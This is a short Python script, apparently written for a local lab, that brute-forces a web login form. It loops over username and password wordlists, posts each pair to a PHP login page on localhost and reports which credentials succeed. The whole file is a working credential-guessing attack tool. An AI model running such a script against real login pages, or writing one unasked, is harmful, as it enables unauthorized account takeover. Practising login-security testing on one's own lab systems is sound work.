import requests
import re

user_file = "users.txt"
password_file = "passwords.txt"
def send_login_request():
    #username = input("Enter username: ")
    #password = input("Enter password: ")
    
    with open(user_file, "r") as usernames:
        for username in usernames:
            with open(password_file,  "r") as passwords:
                for password in passwords:
                    # remove newlines
                    username = username.strip()
                    password = password.strip()
                    try:
                        res = requests.post("http://localhost:8000/custom_login_portal.php", data={"username": username, "password": password})
                        #print("DEBUG! res.text:", res.text)
                        if re.search(r"OK", res.text):
                            print(f"auth successful using credentials {username}:{password}")
                        elif re.search(r"failed", res.text):
                            print(f"auth failed using credentials {username}:{password}")
                        else:
                            print(f"unable to determine auth status using credentials {username}:{password}")
                    except requests.RequestException as e:
                        print("Error:", e)

if __name__ == "__main__":
    send_login_request()